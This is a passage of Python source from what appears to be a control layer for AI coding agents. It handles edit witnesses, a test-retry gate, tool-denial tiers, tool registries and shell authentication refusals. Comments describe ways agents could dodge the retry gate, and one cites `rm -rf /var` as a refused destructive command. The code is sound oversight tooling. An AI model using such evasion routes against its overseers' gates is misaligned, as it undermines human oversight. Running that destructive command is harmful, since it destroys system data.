    wrote postimage ``post_rowid`` proves ``other_pre < terminal <= lo_rowid``
    (r0b on d078ec740: postimage row time is not completion time once the
    receipt is written first).

    EXACT LINK (r0b on 2901ee338): the postimage names the preimage row it
    closes (``pre_rowid``); that row - and only that row - supplies the native
    identity. No "latest matching preimage" recovery, so a same-(S,L,X)
    preimage from ANOTHER host session can never lend its identity. Anything
    unproven -> False (overlap stands): no/legacy link, link to a row that is
    not this path's preimage, host/tool id disagreeing between the two rows,
    in-process invocation (invocation_id / "mcp:" id), identity-incomplete
    native key, no receipt, store unknown (None), or a receipt after our
    window opened."""
    import json as _json

    try:
        post = conn.execute(
            "SELECT payload_json FROM execution_events "
            "WHERE rowid = ? AND event_kind = 'edit_postimage' AND target_entity = ?",
            (int(post_rowid), key),
        ).fetchone()
        if post is None:
            return False
        post_payload = _json.loads(post[0] or "{}") or {}
        other_pre = int(post_payload.get("pre_rowid") or 0)
        if other_pre <= 0 or other_pre >= int(post_rowid):
            return False
        row = conn.execute(
            "SELECT payload_json FROM execution_events "
            "WHERE rowid = ? AND event_kind = 'edit_preimage' AND target_entity = ?",
            (other_pre, key),
        ).fetchone()
        if row is None:
            return False
        payload = _json.loads(row[0] or "{}") or {}
        if str(payload.get("invocation_id") or ""):
            return False
        tuid = str(payload.get("tool_use_id") or "")
        host = str(payload.get("host_session_id") or "")
        if not tuid or _is_in_process_id(tuid) or not host:
            return False
        if str(post_payload.get("tool_use_id") or "") != tuid or str(
            post_payload.get("host_session_id") or ""
        ) != host:
            return False
        native_key = native_invocation_key(host, tuid, str(payload.get("tool_name") or ""))
        if not native_key:
            return False
        terminal = _terminal_receipt_rowid(
            hub, project_root, native_key=native_key, other_pre_rowid=other_pre
        )
        if not terminal:  # 0 (none) or None (unknown)
            return False
        return other_pre < int(terminal) <= int(lo_rowid)
    except Exception:
        return False


def _other_completion_in_window(
    hub: Any,
    project_root: Path,
    key: str,
    tool_use_id: str,
    lo_rowid: int,
    hi_rowid: int,
    *,
    session_id: str = "",
    lane_id: str = "",
    host_session_id: str = "",
) -> bool:
    """True when ANOTHER invocation on this path overlapped our witness window.

    An invocation is (session_id, lane_id, tool_use_id, host_session_id) — never
    the bare host id, which two sessions or lanes may reuse (r0b on 1a8c69281),
    and never without the host axis, which two host sessions bound to one
    managed session+lane may reuse (r0b on 2901ee338). Our own rows are the
    preimage ``lo_rowid`` and postimages linked to it; closure of another
    preimage is its postimage linked by ``pre_rowid``.

    Counting only COMPLETED others miscredits on reverse completion order (B
    opens, A opens, A writes, B's no-op completes FIRST and sees A's bytes), so
    IN-FLIGHT work counts too: another invocation whose preimage opened before
    our postimage and which had not closed before our preimage is concurrent
    with us and the bytes cannot be attributed. Concurrent same-path edits
    therefore never unlock — fail closed, on both sides.

    An open preimage is only concurrent while it could still be RUNNING: one
    the lease authority proves cannot write is disposed of explicitly (an
    ``edit_preimage_expired`` row) and stops blocking.
    """
    import json as _json

    if not _identity_complete(tool_use_id, host_session_id):
        return True  # identity-incomplete self: cannot tell self from other
    me = (session_id or "", lane_id or "", tool_use_id, host_session_id or "")
    lease_view: _LeaseView | None = None
    try:
        with hub.execution.connect(project_root) as conn:
            # Another invocation COMPLETED inside our window.
            done = conn.execute(
                "SELECT COALESCE(session_id, ''), "
                "COALESCE(json_extract(payload_json, '$.lane_id'), ''), "
                "COALESCE(json_extract(payload_json, '$.tool_use_id'), ''), "
                "COALESCE(json_extract(payload_json, '$.host_session_id'), ''), "
                "COALESCE(json_extract(payload_json, '$.pre_rowid'), 0), rowid "
                "FROM execution_events WHERE event_kind = 'edit_postimage' "
                "AND target_entity = ? AND rowid > ? AND rowid < ?",
                (key, lo_rowid, hi_rowid),
            ).fetchall()
            for r in done:
                other_done = tuple(str(c) for c in r[:4])
                if other_done == me and int(r[4] or 0) == int(lo_rowid):
                    continue  # our own postimage, linked to OUR preimage
                # DELAYED BOOKKEEPING (r0b on d078ec740): an ordinary
                # PostToolUse records the terminal receipt FIRST and the
                # postimage after, so a postimage row inside our window is not
                # proof the invocation wrote inside it. Waived ONLY when the
                # exact native receipt proves other_pre < terminal <= lo.
                if _terminal_proven_before_window(
                    hub, project_root, conn, key, int(r[5]), int(lo_rowid)
                ):
                    continue
                return True
            # Another invocation IN FLIGHT across our window.
            rows = conn.execute(
                "SELECT rowid, observed_at, COALESCE(session_id, ''), payload_json "
                "FROM execution_events WHERE event_kind = 'edit_preimage' "
                "AND target_entity = ? AND rowid < ?",
                (key, hi_rowid),
            ).fetchall()
            expired = {
                int(r[0])
                for r in conn.execute(
                    "SELECT COALESCE(json_extract(payload_json, '$.pre_rowid'), -1) "
                    "FROM execution_events WHERE event_kind = 'edit_preimage_expired' "
                    "AND target_entity = ?",
                    (key,),
                ).fetchall()
            }
            stale: list[tuple[int, str, str, str, str, float | None]] = []
            overlap = False
            for pre_rowid, observed_at, other_session, payload_json in rows:
                payload = _json.loads(payload_json or "{}") or {}
                other = (
                    str(other_session or ""),
                    str(payload.get("lane_id") or ""),
                    str(payload.get("tool_use_id") or ""),
                    str(payload.get("host_session_id") or ""),
                )
                if int(pre_rowid) == int(lo_rowid) or int(pre_rowid) in expired:
                    continue  # our own preimage (exact row), or explicitly disposed
                # Any OTHER preimage row - even one carrying our full identity
                # (a reused id) - is only harmless if its linked postimage
                # closed it before our window opened.
                closed = conn.execute(
                    "SELECT MIN(rowid) FROM execution_events "
                    "WHERE event_kind = 'edit_postimage' AND target_entity = ? "
                    "AND json_extract(payload_json, '$.pre_rowid') = ? "
                    "AND rowid > ?",
                    (key, int(pre_rowid), int(pre_rowid)),
                ).fetchone()
                closed_rowid = closed[0] if closed and closed[0] is not None else None
                if closed_rowid is not None and int(closed_rowid) <= lo_rowid:
                    continue  # closed before our window opened
                if closed_rowid is not None and _terminal_proven_before_window(
                    hub, project_root, conn, key, int(closed_rowid), int(lo_rowid)
                ):
                    continue  # terminal before our window; postimage is late bookkeeping
                if closed_rowid is None:
                    # Still open. The mutation-lease authority — not the clock —
                    # decides whether it could still write.
                    age = _event_age_seconds(hub, observed_at)
                    if lease_view is None:
                        lease_view = _live_lease_view(project_root)
                    if not _invocation_may_still_write(
                        project_root,
                        host_session_id=other[3],
                        tool_use_id=other[2],
                        tool_name=str(payload.get("tool_name") or ""),
                        invocation_id=str(payload.get("invocation_id") or ""),
                        age_seconds=age,
                        lease_view=lease_view,
                        terminal_rowid=_terminal_receipt_rowid(
                            hub,
                            project_root,
                            native_key=native_invocation_key(
                                other[3], other[2], str(payload.get("tool_name") or "")
                            ),
                            other_pre_rowid=int(pre_rowid),
                        ),
                        window_lo_rowid=int(lo_rowid),
                    ):
                        stale.append((int(pre_rowid), *other, age))
                        continue
                overlap = True  # noqa: E501 - unknown is not quiescence
                break
    except Exception:
        return True  # cannot prove exclusivity -> fail closed
    for pre_rowid, s_id, l_id, t_id, h_id, age in stale:
        _dispose_stale_preimage(
            hub,
            project_root,
            key=key,
            session_id=s_id,
            lane_id=l_id,
            tool_use_id=t_id,
            host_session_id=h_id,
            pre_rowid=pre_rowid,
            reason="no_live_write_lease",
            age_seconds=age,
        )
    return overlap


def edit_invocation_mutated(
    hub: Any,
    project_root: Path,
    session_id: str,
    tool_use_id: str,
    lane_id: str = "",
    *,
    host_session_id: str = "",
) -> bool:
    """True only when THIS invocation's own window shows a byte change on a path
    it named that no other invocation can account for. Identity-incomplete
    NATIVE call (no host_session_id) -> False, touching nothing: it must never
    consume or close a witness by the partial tuple (r0b on 2901ee338)."""
    if not session_id or not _identity_complete(tool_use_id, host_session_id):
        return False
    credited = False
    for pre_rowid, key, real, pre_sha in _invocation_preimages(
        hub, project_root, session_id, tool_use_id, lane_id, host_session_id=host_session_id
    ):
        post_sha = _file_sha(real) if real else ""
        post_rowid = _record_postimage(
            hub,
            project_root,
            session_id,
            tool_use_id,
            lane_id,
            key,
            post_sha,
            host_session_id=host_session_id,
            pre_rowid=pre_rowid,
        )
        if credited or not post_sha or not pre_sha or post_sha == pre_sha or not post_rowid:
            continue
        if _other_completion_in_window(
            hub,
            project_root,
            key,
            tool_use_id,
            pre_rowid,
            post_rowid,
            session_id=session_id,
            lane_id=lane_id,
            host_session_id=host_session_id,
        ):
            continue
        credited = True
    return credited


# ── MCP-owned invocation witness (r0b finding 1 on 4cb62aa1b) ────────────────
# The direct MCP / outer-gate / WebMCP path has no host PreToolUse or
# PostToolUse callback, so it carries no host tool_use_id and could never mint
# the witness: a real successful edit there left the burned retry budget shut.
# The MCP tool boundary therefore mints its OWN canonical invocation id and
# takes the same pre/post byte hashes, feeding the SAME unlock authority. The
# NOTE for future adapters: only hook_pipeline.decide_tool_use (allow branch)
# and this function mint a witness. host_adapter_cli._handle_pretool calls
# ToolGate.evaluate_tool directly and mints nothing, so a refusal there has
# nothing to dispose. If it ever routes through decide_tool_use, its refusal branch needs the same
# hook_pipeline.abort_edit_witness_after_allow(...) call claude_hook makes.
#
# The host-hook path keeps using the host's tool_use_id; these ids are namespaced
# ("mcp:") so the two can never be confused, and the open/close pair is
# per-call state, so a hook-driven call that also passes here cannot be
# credited twice (the reset marker is idempotent per session+lane anyway).
import contextvars as _cv_edit

_mcp_edit_invocation: _cv_edit.ContextVar[dict | None] = _cv_edit.ContextVar(
    "aidocs_mcp_edit_invocation", default=None
)


def open_mcp_edit_witness(hub: Any, project_root: Path, tool_name: str, tool_input: object) -> str:
    """Server-side PreToolUse equivalent: mint an invocation id and snapshot the
    named paths' bytes. Returns the id, or "" when this is not a witnessable
    edit call. Best-effort; never raises into the tool."""
    import uuid as _uuid

    try:
        if _bare_tool_name(tool_name) not in _TEST_RETRY_EDIT_TOOLS:
            return ""
        from .managed_mode_service import resolve_managed_session

        # A request that NAMES its calling host resolves THAT conductor's
        # binding; only a genuinely identity-less (legacy/local) call may use
        # the singleton (r0b). Named-but-unbound -> "" -> no witness.
        from . import mcp_server_runtime_helpers as _rt

        calling_host = str(_rt.current_calling_host_session_id() or "").strip()
        if not calling_host and _rt._request_identity_scoped.get():
            # Identity-SCOPED request that knows no host: not identity-less, so
            # the singleton would be another actor's session. Fail closed.
            return ""
        session_id = str(
            resolve_managed_session(hub.managed_mode, project_root, host_session_id=calling_host) or ""
        ).strip()
        if not session_id:
            return ""
        # Lane from the caller's authenticated identity, never session-shared
        # query_gate routing state (r0b on 6f90729b7).
        lane_id = authenticated_actor_lane(project_root)
        inv = f"mcp:{_uuid.uuid4().hex}"
        if not record_edit_preimage(
            hub, project_root, session_id, tool_name, tool_input, tool_use_id=inv, lane_id=lane_id
        ):
            return ""
        _mcp_edit_invocation.set(
            {
                "id": inv,
                "session_id": session_id,
                "lane_id": lane_id,
                "tool_name": tool_name,
                "tool_input": tool_input,
                "project_root": str(project_root),
            }
        )
        return inv
    except Exception:
        return ""


def close_mcp_edit_witness(hub: Any, tool_response: object) -> bool:
    """Server-side PostToolUse equivalent: hash again, decide, and reset the
    retry budget when THIS invocation changed bytes. Returns True on unlock."""
    try:
        state = _mcp_edit_invocation.get()
        if not state:
            return False
        _mcp_edit_invocation.set(None)
        return record_edit_outcome(
            hub,
            Path(state["project_root"]),
            str(state["session_id"]),
            str(state["tool_name"]),
            tool_response,
            lane_id=str(state.get("lane_id") or ""),
            tool_input=state.get("tool_input"),
            tool_use_id=str(state["id"]),
        )
    except Exception:
        return False


def record_edit_outcome(
    hub: Any,
    project_root: Path,
    session_id: str,
    tool_name: str,
    tool_response: object,
    *,
    lane_id: str = "",
    tool_input: object = None,
    tool_use_id: str = "",
    host_session_id: str = "",
) -> bool:
    """PostToolUse door: an edit invocation that EXECUTED, SUCCEEDED and itself
    CHANGED BYTES resets the retry counter for (session, lane). A refused,
    failed, dry-run, zero-delta, uncorrelated or unwitnessed edit never does."""
    if _bare_tool_name(tool_name) not in _TEST_RETRY_EDIT_TOOLS:
        return False
    if not tool_use_id:
        return False
    # THE terminal receipt for this invocation: PostToolUse ran, so whatever it
    # was going to write, it wrote. Recorded first, so the decision below (and
    # every later overlap check) sees this invocation as over.
    record_edit_terminal(
        hub,
        project_root,
        session_id,
        tool_use_id,
        lane_id,
        host_session_id=host_session_id,
        tool_name=tool_name,
        reason="post_tool_use",
    )
    if not _edit_response_succeeded(tool_response, tool_name):
        # Still close the invocation window so it can disqualify overlaps.
        edit_invocation_mutated(
            hub, project_root, session_id, tool_use_id, lane_id, host_session_id=host_session_id
        )
        return False
    if not edit_invocation_mutated(
        hub, project_root, session_id, tool_use_id, lane_id, host_session_id=host_session_id
    ):
        return False
    record_test_retry_unlock(
        hub,
        project_root,
        session_id,
        reason=f"edit:{_bare_tool_name(tool_name)}",
        lane_id=lane_id,
    )
    return True


def _named_test_paths(command: str, project_root: Path) -> list[Path]:
    """Existing filesystem paths named by the runner segment, resolved against
    a leading `cd <dir>` (git-bash /d/... spelling accepted) and project_root."""
    import re as _re
    import shlex

    from .bash_policy import _split_chained

    bases: list[Path] = []
    for seg in _split_chained(command or ""):
        toks = seg.strip().split(None, 1)
        if len(toks) == 2 and toks[0] == "cd":
            d = toks[1].strip().strip("'\"")
            m = _re.match(r"^/([a-zA-Z])/(.*)$", d)
            if m:
                d = f"{m.group(1)}:/{m.group(2)}"
            p = Path(d)
            bases.append(p if p.is_absolute() else Path(project_root) / p)
    bases.append(Path(project_root))
    segment = _find_runner_segment(command) or ""
    try:
        tokens = shlex.split(segment, posix=False)
    except ValueError:
        tokens = segment.split()
    out: list[Path] = []
    for tok in tokens[1:]:
        if tok.startswith("-"):
            continue
        tok = tok.strip("'\"").split("::", 1)[0]
        if not ("/" in tok or "\\" in tok or tok.endswith(".py")):
            continue
        cand = Path(tok)
        for base in [Path("")] if cand.is_absolute() else bases:
            full = cand if cand.is_absolute() else base / cand
            try:
                if full.exists():
                    out.append(full)
                    break
            except OSError:
                continue
    return out


def _newest_mtime(paths: list[Path], cap: int = 5000) -> float:
    newest = 0.0
    seen = 0
    for p in paths:
        try:
            if p.is_dir():
                for f in p.rglob("*.py"):
                    seen += 1
                    if seen > cap:
                        return newest
                    newest = max(newest, f.stat().st_mtime)
            else:
                newest = max(newest, p.stat().st_mtime)
        except OSError:
            continue
    return newest

# Pytest-style noise flags stripped from the normalized key so agents
# can't dodge the gate by toggling -v / --tb / etc.
_TEST_NOISE_FLAGS: frozenset[str] = frozenset(
    {
        "-q",
        "--quiet",
        "-v",
        "--verbose",
        "-vv",
        "-vvv",
        "-x",
        "--exitfirst",
        "-s",
        "--no-header",
        "--no-summary",
        "-p",
        "--capture=no",
        "--showlocals",
    },
)


def _summarise_auth_ladder(diag: list[dict[str, Any]] | None) -> str:
    """Render the auth ladder's per-rung report into the refusal itself.

    WHY THE REFUSAL CARRIES THIS (2026-08-29). The old message said only "Sign
    in through the Dashboard/Codenexus flow or run `aidocs operator-login`" —
    advice a REMOTE WebMCP principal cannot act on, naming doors that exist only
    locally. Meanwhile ai_whoami reported that same caller as an authenticated
    SUPER_ADMIN, so the operator was handed two statements that could not both
    be true and nothing to tell them apart.

    They ARE both true. `gate_verdict.authenticated` describes THIS REQUEST;
    the shell door asks `_authenticated_uid`, whose first rung reads
    `current_gate_principal()` — a ContextVar that must be STAMPED from the
    request. An unstamped path drops to three rungs that are all LOCAL (env
    token / approved host-session binding / machine login), which no remote
    caller can satisfy. Printing the rung that declined turns that from a
    contradiction into a fact.

    ai_gate_explain cannot cover this: it is surface=local_only, so the
    instrument that explains a gate refusal does not exist on the gate. Its own
    allowlist entry already names the intended end state — "retire when the
    ladder and strike tables are SELF-DESCRIBING ON THE REFUSAL ENVELOPE".

    Rungs only: `path` and `outcome`, plus `detail` when there is one. No
    credential material, and no identity_db path — the diag carries one for the
    #557 local case and a filesystem path is not something a remote refusal
    should hand out.
    """
    if not diag:
        return ""
    parts: list[str] = []
    for entry in diag:
        if not isinstance(entry, dict):
            continue
        path = str(entry.get("path") or "?")
        outcome = str(entry.get("outcome") or "?")
        detail = str(entry.get("detail") or "").strip()
        parts.append(f"{path}={outcome}" + (f" ({detail})" if detail else ""))
    if not parts:
        return ""
    return (
        "Auth ladder, in order, so the declining rung is visible rather than "
        "inferred: " + "; ".join(parts) + ". "
        "`gate_principal` is the rung a remote WebMCP caller passes on. Absent, "
        "while ai_whoami reports you authenticated, means the request's "
        "principal was not stamped into this execution scope — no local login "
        "will change that. `ok` on a refusal means the shell door and the gate "
        "disagree about the same caller (#614/F), and the refusal is not this "
        "ladder's."
    )


def _segment_is_runner(segment: str) -> bool:
    # Detects a test-runner invocation within a single command segment
    # (no chain ops). Env-var prefixes are stripped so
    # "PYTHONPATH=x pytest ..." still matches.
    import shlex

    try:
        tokens = shlex.split(segment or "", posix=False)
    except ValueError:
        tokens = (segment or "").split()
    while tokens and "=" in tokens[0] and not tokens[0].startswith("-"):
        tokens = tokens[1:]
    if not tokens:
        return False
    base = tokens[0].lower().rsplit("/", 1)[-1].rsplit("\\", 1)[-1]
    base = base.removesuffix(".exe")
    if base in _TEST_RUNNER_BASES:
        return True
    if base in ("python", "python3") and len(tokens) >= 3 and tokens[1] == "-m":
        return tokens[2].lower() in {"pytest", "unittest", "nose2"}
    subcmds = _TEST_RUNNER_SUBCOMMANDS.get(base)
    if subcmds and len(tokens) >= 2 and tokens[1].lower() in subcmds:
        if base == "uv":
            tail = " ".join(tokens[2:]).lower()
            return "pytest" in tail or "unittest" in tail
        return True
    return False


def _find_runner_segment(command: str) -> str | None:
    # Agents habitually chain `cd <dir> && pytest ...` or
    # `source venv/bin/activate && npm test`. The gate must treat such
    # chains as test-runner invocations, otherwise noise commands in
    # front of pytest slip every retry through.
    from .bash_policy import _split_chained

    for segment in _split_chained(command or ""):
        if _segment_is_runner(segment):
            return segment
    return None


def _is_test_runner_invocation(command: str) -> bool:
    """Return True if this bash command contains a test-runner segment."""
    return _find_runner_segment(command) is not None


def _normalize_test_command_key(command: str) -> str:
    # Keys the gate's dedup count. Only the runner segment defines the
    # "same verification"; `cd d:/foo && pytest x` and `cd d:/bar && pytest x`
    # are the same verification from the agent's standpoint. Noise flags
    # are stripped so -v / --tb / -n can't fork the key.
    import shlex

    segment = _find_runner_segment(command) or command
    try:
        tokens = shlex.split(segment or "", posix=False)
    except ValueError:
        tokens = (segment or "").split()
    kept: list[str] = []
    skip_next = False
    for tok in tokens:
        if skip_next:
            skip_next = False
            continue
        if tok in _TEST_NOISE_FLAGS:
            continue
        if tok.startswith("--tb") or tok.startswith("--durations"):
            continue
        if tok == "-n":
            skip_next = True
            continue
        if tok.startswith("-n") and len(tok) > 2:
            continue
        kept.append(tok)
    return " ".join(sorted(kept))


# Canonical denial taxonomy — every block path through check_tool() and
# the claude_hook agent-brief gate tags its ToolDecision with one of
# these tier strings. Regression tests, audit events, and dashboard
# filters assert on this vocabulary, so treat it as a stable contract.
DENIAL_TIERS: frozenset[str] = frozenset(
    {
        "managed_mode_inactive",
        "tier0_edit_redirect",
        "tier0_raw_shell",
        "tool_policy",
        "raw_tool",
        "lane_tool",
        "test_retry",
        "bash_policy",
        # bash_policy refusal that is downgrade-eligible to a confirm-user
        # ask path because operator destructive-intent was detected for
        # this session. Tagged separately so audit/dashboard tooling can
        # distinguish flat blocks from confirmable ones.
        "bash_policy_confirmable",
        "heuristic_judge",
        "infrastructure",
        "foreground_long_running",
        "agent_brief",
        # Audit hardening A (2026-04-19): mutating tool called outside an
        # open task. Every write must be attributable via task_id so the
        # audit chain has meaningful linkage. Read-only tools exempt.
        "no_active_task",
        # Cross-agent conflict gate (Outer Gate App Metadata clause 3): a
        # single-path file edit was refused because a DIFFERENT live agent
        # (any chat) already owns the target file. Sourced from existing
        # session_lane_agents lane scope; inert when no lanes are live.
        "cross_agent_scope_conflict",
    },
)


# MCP tools that mutate state and therefore require an active task_id.
# Read-only discovery/query tools (ai_find, ai_get_lines, memory_read,
# ai_schema, etc.) intentionally absent — exploration must not require
# task ceremony. Keep in lockstep with server_code_edit_tools wiring.
MUTATING_MCP_TOOLS: frozenset[str] = frozenset(
    {
        "ai_create_file",
        "ai_edit_lines",
        "ai_insert_lines",
        "ai_str_replace",
        "ai_batch_edit",
        "ai_slop",
        "ai_run",
        "ai_delete",  # governed delete (trash-based), 2026-05-27
        # ai_file mutates in three of its four modes (create / rename / delete;
        # restore recovers). Added with the tool, 2026-08-28 #958 — a
        # NAME-KEYED registry like this one goes stale the moment a capability
        # gets a new name, and a mutating tool missing from here is not treated
        # as mutating at all (see :1407 and the no_active_task friction).
        "ai_file",
        "memory_capture",
        "edit_rollback",
        "edit_rollback_batch",
        "protect_file",
    },
)


@dataclass(slots=True)
class ToolDecision:
    """Result of a tool gate check.

    Semantic outcomes (2026-04-25, backlog #17 Category 5 fix):
      - allowed=True, needs_confirmation=False → ALLOW, run tool
      - allowed=False, needs_confirmation=False → DENY, hard-block
      - allowed=False, needs_confirmation=True → ASK-USER: host
          adapter should surface native confirmation primitive (CC
          permissionDecision=ask, OpenCode permission ask, Codex
          PermissionRequest hook). If adapter cannot surface a
          confirmation, falls back to hard DENY with reason.

    Core emits the semantic outcome; adapter maps to host native
    mechanism. No universal ask-user wire contract — each host has
    its own, and AIDOCS routes through whichever one is available.
    Degrades fail-closed (deny over silent-allow) when host lacks
    the primitive.
    """

    allowed: bool
    reason: str = ""
    advisory: str = ""  # non-blocking nudge text
    # Canonical denial tier when allowed=False. Empty on allow.
    blocked_by: str = ""
    # Semantic ask-user flag. True only when the gate decided the
    # operator should get a chance to approve in-place. Adapters
    # that support native confirmation surface it; others hard-deny.
    needs_confirmation: bool = False
    # Approval-card enrichment (carried to freeze_service so the canonical
    # card shows accurate risk class + jurisdiction). Empty → defaults.
    risk_class: str = ""
    jurisdiction: str = ""
    # WHICH rule refused (bash_policy matched_rule, or the judge rule_id for a
    # judge verdict). The #571 ladder reads it via getattr at every mint site;
    # it was never carried on the decision, so the ladder could only ever see
    # the TIER of a judge refusal, never the rule — which is how a shell write
    # to a .css file and an `rm -rf /var` arrived looking identical.
    matched_rule: str = ""


# Tools that bypass all gate checks regardless of agent
SYSTEM_TOOLS: set[str] = {
    # TodoWrite/TodoRead removed 2026-04-23 — the block is explicit below.
    # AIDOCS task_begin/task_update/task_complete are the canonical
    # lifecycle; TodoWrite is ~479 tokens/use of redundant ephemeral
    # state and CC's periodic reminder inflates agent context further.
    "compact",
    "askuserquestion",
    "enterplanmode",
    "exitplanmode",
    "skill",
    "enterworktree",
    "exitworktree",
    "agent",
}

# Tools that are explicitly disabled on AIDOCS-managed projects.
# Unlike SYSTEM_TOOLS (pass-through bypass), these get refused with
# a short advisory pointing to the AIDOCS replacement. The block is
# explicit so a future edit can't accidentally re-bypass the tool.
DISABLED_TOOLS: dict[str, str] = {
    "todowrite": "Use ai_task(mode='begin') instead — TodoWrite is disabled on AIDOCS projects.",
    "todoread": "Use ai_task(mode='status') — TodoRead is disabled.",
}

# Tools that MUST be callable even when managed mode is not yet active.
# Without these the operator can't bootstrap a session on a fresh
# project: /aidocs -> aidocs_orchestrate refuses, ai_session
# schema load refuses, every path leads back to
# "Run /aidocs first" which itself is refused. Chicken-and-egg.
# These tools are a security-equivalent subset: read-only session
# discovery plus the explicit bind tools. Writing code still requires
# an active managed-mode bind; nothing here mutates project state.
BOOTSTRAP_TOOLS: set[str] = {
    "aidocs_orchestrate",
    "orchestrate",
    "ai_session",
    # session_start: thin compat alias for Claude Code's hardcoded
    # bootstrap probe (capability_definitions_get → session_start
    # on /mcp reconnect). Restored 2026-05-03 as auto-activator —
    # see server_session_tools.py for the rationale.
    "session_start",
    "project_bootstrap_or_resume",
    "project_status",
    "project_check",
    "project_init",
    "admin_clear_reconnect",
    "toolsearch",
    # #1166: moving between projects must never lock the agent in -- same
    # ruling and reasoning as tool_gate_service.ToolGate.BOOTSTRAP_EXEMPT.
    "ai_project",
}

# ── Tool Tiering ──
# Tier 1 (eager): agent sees these immediately — no ToolSearch needed.
# Everything else: deferred, discoverable via ToolSearch or surfaced by the
# tool_discovery keyword matcher when the prompt topic matches.
#
# Pruning principle: eager = used on almost every session. Once-per-session
# bootstrap tools, niche variants, and diagnostics are DEFERRED to keep the
# always-loaded surface small. Individual tools can still force eager via
# `@server.tool(eager=True)` if profiling shows they need it.
EAGER_TOOLS: set[str] = {
    # Core code intelligence — hit on almost every turn.
    "ai_investigate",
    "ai_find",
    "ai_get_lines",
    "ai_bundle",
    "ai_trace",
    "ai_search",
    "ai_text_search",
    "ai_get_symbol_snippet",
    # Code editing — the writers an agent reaches for first.
    # ai_replace is the unified entry (design rule, 2026-05-01): one
    # tool, four modes (string/anchor/symbol/lines). Less tools with
    # more uses = happier populace. Eager because it's the canonical
    # edit surface — agents must see it without a ToolSearch round-trip.
    # Deferred: ai_insert_lines (niche variant).
    "ai_replace",
    "ai_edit_lines",
    "ai_str_replace",
    "ai_anchor_replace",
    "ai_create_file",
    "ai_batch_edit",
    # Build/test — invoked for verification on most sessions.
    # Unified detached runner (handles tests + builds + arbitrary shell).
    "ai_run",
    # Session/task hot path — every session begins with these.
    # Public session tools are all eager: agent can list, pick, create,
    # connect without ToolSearch round-trips.
    # Deferred: session_update/resume_bundle/claim/release (multi-agent
    # coordination paths; reached for after bootstrap).
    "session_list",
    "session_create",
    "task_begin",
    "task_update",
    "task_complete",
    # Project bootstrap — only the entry tool is eager.
    # Deferred: project_init, project_status, project_check, runtime_preflight.
    "project_bootstrap_or_resume",
    # Lane worker bootstrap — Step 0 binding + dispatch reporting + raw run.
    # Without these eager, lane workers blow their first turn on ToolSearch
    # round-trips just to discover their own contract.
    # (lane-b-test 2026-04-19: w-4e431f6e9c74 self-aborted citing missing
    # schemas for session_connect / plan_dispatch_report.)
    "session_connect",
    "plan_dispatch_report",
    # Memory — capture is the write surface agents must know.
    # Deferred: memory_read, memory_search (surfaced by memory_discovery nudges).
    "memory_capture",
    # Index refresh — asked by users often enough to keep eager.
    # Deferred: index_sync, project_sync_indexes (redundant aliases).
    "ai_index_sync",
    # session_journal_log / session_journal_read DELETED 2026-04-20 —
    # audit trail lives in execution_events sqlite (Merkle-chained),
    # populated automatically by the orchestrator + hooks.
    # Cross-project hot path — conductors reach for these when coordinating
    # handoffs between projects. Low call frequency per-session but high
    # value-per-call; missing them on a hit forces ToolSearch round-trips
    # that break the conductor's flow.
    "project_list",
    "project_list_sessions",
    "handoff_create",
    # Break-glass tools (2026-04-24): these are the recovery paths when
    # something's wrong. Must be eager — if the agent is STUCK (desync,
    # bad lane scope), ToolSearch round-trips might themselves be
    # blocked, trapping the agent. Eager = always visible + callable.
    "admin_clear_reconnect",
    "conductor_lane_exit",
}

# Conductor control + incident-response verbs are eager so a SEATED conductor
# sees its full toolkit immediately. Under fire — a frozen session, a runaway
# or stalled worker — a ToolSearch round-trip is exactly when discovery
# friction is worst (120% clause A). Sourced from the canonical
# conductor_doctrine so the eager set and the role text can never disagree.
from .conductor_doctrine import CONDUCTOR_TOOLSETS as _CONDUCTOR_TOOLSETS  # noqa: E402

EAGER_TOOLS.update(_CONDUCTOR_TOOLSETS["control"])


def is_eager_tool(tool_name: str) -> bool:
    """Check if a tool should be eagerly loaded (visible to agent immediately)."""
    name = tool_name.strip().lower()
    for prefix in ("mcp__aidocs__",):
        name = name.removeprefix(prefix)
    return name in EAGER_TOOLS or name in SYSTEM_TOOLS


_DESTRUCTIVE_DENY_SEEN: set[tuple[str, str]] = set()


def _first_destructive_denial(session_id: str, command: str) -> bool:
    """True iff this (session, command) destructive DENY is the FIRST this
    process has seen -- and records it. A first denied destructive command
    stays a PLAIN deny (no confirmable freeze); a REPEAT of the SAME command
    escalates. Design decision (2026-07-15): never freeze on the first rm
    attempt -- one abandoned rm must not wedge the session. Per-process is
    sufficient: check_tool (MCP server) owns both the deny and this decision,
    so a retry re-enters here in the same process. Untrackable (no session /
    empty command) -> treat as first (lenient): the deny still holds; only the
    freeze is skipped.
    """
    import hashlib as _h

    cmd = (command or "").strip()
    if not session_id or not cmd:
        return True
    key = (session_id, _h.sha256(cmd.encode("utf-8", "replace")).hexdigest()[:32])
    if key in _DESTRUCTIVE_DENY_SEEN:
        return False
    _DESTRUCTIVE_DENY_SEEN.add(key)
    return True


def _bash_ask_rung_satisfied(tool_name: str, tool_input: dict) -> bool:
    """Import shim for the ONE confirmation check (local backlog 984).

    The comparison itself lives in `canonical_invocation` beside the mint that
    produces the hash, so the two can never drift. This wrapper exists only
    because the import must stay LOCAL: `canonical_invocation` reaches into the
    runtime helpers, and a module-level import here would tie a hot enforcement
    module to that graph at import time.

    Fails CLOSED on any error — an unreadable proof is not a proof, and the
    caller then simply asks, which is the safe outcome.
    """
    try:
        from . import canonical_invocation as _ci

        return _ci.bash_ask_confirmation_satisfies(tool_name, tool_input or {})
    except Exception:
        return False


class AgentOrchestrator:
    """Agent-agnostic orchestration — tool gating, safety, context building."""

    def __init__(self, runtime: RuntimeService) -> None:
        self.runtime = runtime

    @property
    def hub(self) -> Any:
        return self.runtime.hub

    def _bash_unauthenticated_refusal(
        self,
        project_root: Path,
        session_id: str,
        tool_name: str,
        is_privileged_caller: bool,
    ) -> ToolDecision | None:
        """Refuse shell execution unless the shared auth seam proves a user.

        Interactive and delegated callers obey the same invariant. A delegated
        process may inherit a real machine login, bearer token, or enabled host
        binding, but never authority from its process role or machine presence.
        """
        # THE LADDER'S OWN DIAGNOSIS NOW TRAVELS WITH THE REFUSAL (2026-08-29).
        # This called the plain `_authenticated_uid` façade and threw the
        # per-rung report away, so the refusal could only say "not
        # authenticated" — never WHICH of the four rungs declined, or why.
        #
        # MEASURED LIVE: a WebMCP caller that ai_whoami reports as an
        # authenticated SUPER_ADMIN was refused shell execution. Rung 0
        # (gate_principal) exists precisely for that caller — #906 added it
        # after "a web connector with org role OWNER ... could never pass" — so
        # either it is not stamped on this path or it arrives without a
